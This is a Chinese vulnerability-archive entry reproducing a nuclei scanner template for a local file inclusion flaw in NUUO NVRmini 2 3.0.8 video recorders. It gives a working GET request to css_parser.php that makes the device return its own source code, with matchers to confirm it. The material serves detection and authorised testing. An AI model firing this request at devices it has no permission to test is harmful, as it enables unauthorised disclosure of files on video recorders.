---
title: 'nuuo-file-inclusion: NUUO NVRmini 2 3.0.8 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NUUO NVRmini 2 3.0.8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nuuo-file-inclusion.yaml
biupoc_url: https://poc.biu.life/ti/2mzovpSNcSTuHI5w1QafNGi4Z_fTQI-gbezDNVXg3hYkWsiLrDbRths_tdBUgvJuLpz18IzRP4FQ1VQ9JQyx_F3k6a2C4ATvnkVEWeIDCB1l
references:
- https://www.exploit-db.com/exploits/40211
- https://beaglesecurity.com/blog/vulnerability/nuuo-nvrmini-local-file-disclosure.html
- https://github.com/sh1inroot-alt/nuuo-file-inclusion
- https://www.exploit-db.com/exploits/40209
- https://www.exploit-db.com/exploits/40214
- https://www.exploit-db.com/exploits/40212
- https://www.exploit-db.com/exploits/40210
---

# nuuo-file-inclusion: NUUO NVRmini 2 3.0.8 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2mzovpSNcSTuHI5w1QafNGi4Z_fTQI-gbezDNVXg3hYkWsiLrDbRths_tdBUgvJuLpz18IzRP4FQ1VQ9JQyx_F3k6a2C4ATvnkVEWeIDCB1l) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NUUO NVRmini 2 3.0.8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NUUO NVRmini 2 3.0.8 is vulnerable to local file inclusion.

## PoC

```yaml
id: nuuo-file-inclusion

info:
  name: NUUO NVRmini 2 3.0.8 - Local File Inclusion
  author: princechaddha
  severity: high
  description: NUUO NVRmini 2 3.0.8 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/40211
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,edb,nuuo,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/css_parser.php?css=css_parser.php"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "$_GET['css']"

      - type: word
        part: header
        words:
          - "text/css"

      - type: status
        status:
          - 200
# digest: 490a004630440220017fe38e0b1c83989342221d514c7a168d8f79d046b116262b16c8e94235f4dc02206e77771ba27ae68f5aff3700e77025722466c1c7f7b7b43110ac587264cb6069:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nuuo-file-inclusion-nuuo-nvrmini-2-3-0-8-local-file-inclusion.yaml`](../../pocs/2025/2025_nuuo-file-inclusion-nuuo-nvrmini-2-3-0-8-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nuuo-file-inclusion.yaml
- https://www.exploit-db.com/exploits/40211
- https://beaglesecurity.com/blog/vulnerability/nuuo-nvrmini-local-file-disclosure.html
- https://github.com/sh1inroot-alt/nuuo-file-inclusion
- https://www.exploit-db.com/exploits/40209
- https://www.exploit-db.com/exploits/40214
- https://www.exploit-db.com/exploits/40212
- https://www.exploit-db.com/exploits/40210
